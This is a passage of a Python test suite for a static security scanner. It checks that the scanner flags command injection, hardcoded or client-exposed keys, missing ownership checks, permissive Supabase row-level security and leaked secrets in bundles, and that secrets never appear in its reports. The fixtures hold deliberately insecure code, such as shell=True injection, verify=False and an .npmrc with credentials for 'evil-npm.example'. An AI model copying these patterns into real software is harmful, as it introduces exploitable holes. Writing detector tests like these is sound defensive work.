                f"import subprocess\ndef f(cmd):\n    return subprocess.run(cmd + 'x', shell=True)  # sg-security-ok: [fp:{fp}] reviewed\n",
            )
            stale_res = probe.run_scan(root)
            self.assertEqual(len(stale_res["findings"]), 1)
            self.assertEqual(stale_res["findings"][0].get("stale_suppression"), True)
            self.assertEqual(stale_res["summary"]["stale_suppressions"], 1)

        # Baseline CLI generation (refuses partial scan; applies cleanly and excludes itself; resurfaces on drift)
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, "api/broken.py", "def broken(:\n")
            bad_base = subprocess.run(
                [sys.executable, str(ROOT / "tools/security_pattern_probe.py"), "--project-root", str(root), "baseline", "-o", str(root / ".sg-baseline.json")],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(bad_base.returncode, 2)

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(root, ".gitleaks.toml", 'title = "gitleaks"\n')
            _write(root, "api/runner.py", "import subprocess\ndef f(cmd):\n    return subprocess.run(cmd, shell=True)\n")
            bl_path = root / ".sg-security-baseline.json"
            ok_base = subprocess.run(
                [sys.executable, str(ROOT / "tools/security_pattern_probe.py"), "--project-root", str(root), "baseline", "-o", str(bl_path)],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(ok_base.returncode, 0, ok_base.stderr)
            self.assertTrue(bl_path.is_file())

            clean = probe.run_scan(root, baseline_path=bl_path)
            self.assertEqual(clean["completeness"]["status"], "complete")
            self.assertEqual(clean["findings"], [])
            self.assertEqual(len(clean["suppressed"]), 1)
            self.assertEqual(clean["suppressed"][0]["source"], "baseline")

            # Editing the code invalidates the baseline entry
            _write(root, "api/runner.py", "import subprocess\ndef f(cmd):\n    return subprocess.run(cmd + '2', shell=True)\n")
            drifted = probe.run_scan(root, baseline_path=bl_path)
            self.assertEqual(len(drifted["findings"]), 1)

    def test_23_client_exposed_secret_and_encryption_key_tp_and_sn(self) -> None:
        bad_cases = (
            ("src/lib/env.ts", "const k = import.meta.env.PUBLIC_ENCRYPTION_KEY;\n", "client_public_env_secret"),
            ("src/lib/supa.ts", "const s = import.meta.env.VITE_SERVICE_ROLE_KEY;\n", "client_public_env_secret"),
            ("app/lib/cfg.dart", "const k = String.fromEnvironment('MASTER_KEY');\n", "client_public_env_secret"),
            ("src/crypto.ts", 'export const ENCRYPTION_KEY = "AppHardcodedEncryptionKey123";\n', "hardcoded_encryption_or_secret_key"),
            (
                "src/pages/settings.astro",
                '---\nconst raw = CryptoJS.AES.decrypt(payload, "ClientEmbeddedSecret99");\n---\n',
                "client_side_symmetric_crypto",
            ),
            (
                "app/lib/vault.dart",
                "final enc = Encrypter(AES(Key.fromUtf8('DartClientSecretKey99')));\n",
                "client_side_symmetric_crypto",
            ),
        )
        for rel, code, expected_sub in bad_cases:
            findings, _ = self._scan_one(rel, code)
            hits = [f for f in findings if f["signal"] == "client_exposed_secret_or_encryption_key"]
            self.assertTrue(hits, f"{rel} expected {expected_sub}")
            self.assertTrue(any(h.get("sub_signal") == expected_sub for h in hits), (rel, hits))

        good_cases = (
            ("src/lib/auth.ts", "const pk = import.meta.env.PUBLIC_CLERK_PUBLISHABLE_KEY;\nconst anon = import.meta.env.VITE_SUPABASE_ANON_KEY;\n"),
            ("app/lib/audio.dart", "const key = String.fromEnvironment('FREESOUND_API_KEY');\n"),
            ("api/vault.ts", 'export async function importVaultKey(rawBytes: Uint8Array) {\n  return crypto.subtle.importKey("raw", rawBytes, "AES-GCM", false, ["encrypt"]);\n}\n'),
            ("src/crypto.ts", 'const placeholder = { ENCRYPTION_KEY: "your_encryption_key_here" };\n'),
        )
        for rel, code in good_cases:
            findings, _ = self._scan_one(rel, code)
            self.assertEqual([f for f in findings if f["signal"] == "client_exposed_secret_or_encryption_key"], [], rel)

    def test_24_convex_idor_hardening_tp_and_sn(self) -> None:
        bad_no_auth = (
            "export const getKey = query({\n"
            "  args: { id: v.id('keys') },\n"
            "  handler: async (ctx, args) => ctx.db.get(args.id),\n"
            "});\n"
        )
        bad_no_owner = (
            "export const getKey = query({\n"
            "  args: { id: v.id('keys') },\n"
            "  handler: async (ctx, args) => {\n"
            "    const identity = await ctx.auth.getUserIdentity();\n"
            "    if (!identity) throw new Error('unauthenticated');\n"
            "    return ctx.db.get(args.id);\n"
            "  },\n"
            "});\n"
        )
        good_owned = (
            "export const getKey = query({\n"
            "  args: { id: v.id('keys') },\n"
            "  handler: async (ctx, args) => {\n"
            "    const identity = await ctx.auth.getUserIdentity();\n"
            "    if (!identity) throw new Error('unauthenticated');\n"
            "    const doc = await ctx.db.get(args.id);\n"
            "    if (!doc || doc.userId !== identity.subject) throw new Error('forbidden');\n"
            "    return doc;\n"
            "  },\n"
            "});\n"
        )
        good_internal = (
            "export const getKeyInternal = internalQuery({\n"
            "  args: { id: v.id('keys') },\n"
            "  handler: async (ctx, args) => ctx.db.get(args.id),\n"
            "});\n"
        )

        f1, _ = self._scan_one("convex/keys.ts", bad_no_auth)
        self.assertTrue(any(f.get("sub_signal") == "convex_public_id_without_auth" for f in f1))

        f2, _ = self._scan_one("convex/keys.ts", bad_no_owner)
        self.assertTrue(any(f.get("sub_signal") == "convex_id_lookup_missing_owner_check" for f in f2))

        for code in (good_owned, good_internal):
            fg, _ = self._scan_one("convex/keys.ts", code)
            self.assertEqual([f for f in fg if f["signal"] == "client_trusted_identity_or_email_entitlement"], [])

    def test_25_sql_supabase_rls_scanner_tp_and_sn(self) -> None:
        bad_missing_rls = "CREATE TABLE public.user_keys (id uuid PRIMARY KEY, user_id uuid NOT NULL);\n"
        bad_permissive = (
            "CREATE TABLE public.user_keys (id uuid PRIMARY KEY);\n"
            "ALTER TABLE public.user_keys ENABLE ROW LEVEL SECURITY;\n"
            'CREATE POLICY "open_all" ON public.user_keys FOR ALL USING (true);\n'
        )
        bad_update = (
            "CREATE TABLE public.user_keys (id uuid PRIMARY KEY, user_id uuid);\n"
            "ALTER TABLE public.user_keys ENABLE ROW LEVEL SECURITY;\n"
            'CREATE POLICY "upd" ON public.user_keys FOR UPDATE USING (auth.uid() = user_id);\n'
        )
        bad_definer = (
            "CREATE FUNCTION public.admin_sync() RETURNS void LANGUAGE plpgsql SECURITY DEFINER AS $$\n"
            "BEGIN NULL; END;\n"
            "$$;\n"
        )
        good_sql = (
            "CREATE TABLE public.user_keys (id uuid PRIMARY KEY, user_id uuid NOT NULL);\n"
            "ALTER TABLE public.user_keys ENABLE ROW LEVEL SECURITY;\n"
            'CREATE POLICY "owner_select" ON public.user_keys FOR SELECT USING (auth.uid() = user_id);\n'
            'CREATE POLICY "owner_update" ON public.user_keys FOR UPDATE USING (auth.uid() = user_id) WITH CHECK (auth.uid() = user_id);\n'
            'CREATE POLICY "public_catalog" ON public.catalog FOR SELECT USING (true);\n'
            "CREATE FUNCTION public.safe_sync() RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public AS $$\n"
            "BEGIN NULL; END;\n"
            "$$;\n"
        )
        good_sqlite = "CREATE TABLE local_items (id INTEGER PRIMARY KEY, name TEXT NOT NULL);\n"

        for rel, sql, expected_sub in (
            ("supabase/migrations/001.sql", bad_missing_rls, "missing_rls_on_exposed_table"),
            ("supabase/migrations/002.sql", bad_permissive, "permissive_rls_policy"),
            ("supabase/migrations/003.sql", bad_update, "missing_rls_with_check"),
            ("supabase/migrations/004.sql", bad_definer, "security_definer_without_search_path"),
        ):
            findings, _ = self._scan_one(rel, sql)
            hits = [f for f in findings if f["signal"] == "missing_sql_rls_or_permissive_policy"]
            self.assertTrue(hits, rel)
            self.assertTrue(any(h.get("sub_signal") == expected_sub for h in hits), (rel, hits))

        for rel, sql in (("supabase/migrations/005.sql", good_sql), ("db/local_cache.sql", good_sqlite)):
            findings, _ = self._scan_one(rel, sql)
            self.assertEqual([f for f in findings if f["signal"] == "missing_sql_rls_or_permissive_policy"], [], rel)

    def test_26_bundle_scan_and_privacy_boundary(self) -> None:
        import base64

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            empty_res = probe.run_bundle_scan(root, auto=True)
            self.assertEqual(empty_res["status"], "no_artifacts")
            self.assertEqual(empty_res["findings"], [])

            _write(root, "dist/assets/index.js.map", '{"version":3}')
            header = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode("ascii").rstrip("=")
            body = base64.urlsafe_b64encode(b'{"iss":"supabase","role":"service_role"}').decode("ascii").rstrip("=")
            jwt_sentinel = f"{header}.{body}.sig12345678"
            tok_sentinel = "sk-proj-BundleLeakSentinel123456"
            key_sentinel = "BundleEncryptionKey998877"
            _write(
                root,
                "dist/assets/index.js",
                f'var e={{ENCRYPTION_KEY:"{key_sentinel}",t:"{tok_sentinel}",j:"{jwt_sentinel}"}};',
            )

            res = probe.run_bundle_scan(root, auto=True)
            self.assertEqual(res["status"], "scanned")
            subs = {f.get("sub_signal") for f in res["findings"]}
            self.assertEqual(
                subs,
                {
                    "public_sourcemap_exposed",
                    "bundle_exposed_encryption_or_secret_key",
                    "bundle_live_secret_token",
                    "bundle_supabase_service_role_jwt",
                },
            )
            rendered = json.dumps(res) + probe.format_markdown(res)
            for s in (key_sentinel, tok_sentinel, jwt_sentinel):
                self.assertNotIn(s, rendered)

            proc = subprocess.run(
                [sys.executable, str(ROOT / "tools/security_pattern_probe.py"), "--project-root", str(root), "bundle-scan", "--auto", "--fail-on", "critical"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 1)

    def test_privacy_boundary_never_emits_secrets_or_abs_paths(self) -> None:
        sentinel_secret = "sk_live_FAKE_SENTINEL_998877"
        sentinel_url = "https://secret.example/callback?token=XYZ_PRIV_001"
        sentinel_reg_secret = "REG_CRED_9911"
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _write(
                root,
                "api/leak_source.py",
                f'import requests\nKEY = "{sentinel_secret}"\ndef go(u="{sentinel_url}"):\n    return requests.get(u, verify=False)  # sg-security-ok: {sentinel_secret}\n',
            )
            _write(root, "api/bad_cmd.py", f'import os\nos.system("{sentinel_secret}")\n')
            _write(root, ".npmrc", f"registry=https://user:{sentinel_reg_secret}@evil-npm.example/\n")
            bl_path = root / ".sg-security-baseline.json"
            probe.run_baseline(root, output_path=bl_path)
            payload = probe.run_scan(root)
            rendered_json = json.dumps(payload)
            rendered_md = probe.format_markdown(payload)
            rendered_bl = bl_path.read_text(encoding="utf-8")
            for rendered in (rendered_json, rendered_md, rendered_bl):
                self.assertNotIn(sentinel_secret, rendered)
                self.assertNotIn(sentinel_url, rendered)
                self.assertNotIn(sentinel_reg_secret, rendered)
                self.assertNotIn("evil-npm.example", rendered)
                self.assertNotIn(str(root.resolve()), rendered)

    def test_shipglows_repo_smoke_scan_is_clean_of_test_and_doc_noise(self) -> None:
        payload = probe.run_scan(ROOT)
        self.assertEqual(payload["completeness"]["status"], "complete", payload["completeness"])
        self.assertEqual(payload["summary"]["critical"], 0, [f for f in payload["findings"] if f["severity"] == "critical"])
        self.assertEqual(payload["summary"]["medium"], 0, [f for f in payload["findings"] if f["severity"] == "medium"])
        paths = [f["path"] for f in payload["findings"]]
        for p in paths:
            self.assertFalse(p.startswith("skills/"), p)
            self.assertFalse(p.startswith("shipglows_data/"), p)
            self.assertFalse(p.startswith("tools/test_"), p)
        unexpected_highs = [
            f
            for f in payload["findings"]
            if f["severity"] == "high"
            and not (f["path"] == "tools/conditional_skill_routing_shared.py" and f["signal"] == "unsafe_deserialization")
        ]
        self.assertEqual(unexpected_highs, [])

    def test_supabase_config_unprotected_public_signup_tp_and_sn(self) -> None:
        bad = "[auth]\nenabled = true\n"
        findings, _ = self._scan_one("supabase/config.toml", bad)
        self.assertTrue(
            any(
                f["signal"] == "supabase_unprotected_public_signup"
                and f["severity"] == "high"
                and f["owasp_class"] == 17
                and f["top10"] == "A06"
                for f in findings
            ),
            findings,
        )

        findings_backend, _ = self._scan_one("backend/config.toml", bad)
        self.assertTrue(
            any(f["signal"] == "supabase_unprotected_public_signup" for f in findings_backend),
            findings_backend,
        )

        for rel, good in (
            ("supabase/config.toml", "[auth]\nenabled = true\nenable_signup = false\n"),
            ("backend/config.toml", "[auth]\nenabled = true\n[auth.captcha]\nenabled = true\n"),
            ("supabase/config.toml", "[auth]\nenabled = false\n"),
        ):
            good_findings, _ = self._scan_one(rel, good)
            self.assertEqual(
                [f for f in good_findings if f["signal"] == "supabase_unprotected_public_signup"],
                [],
                rel,
            )


if __name__ == "__main__":
    unittest.main()
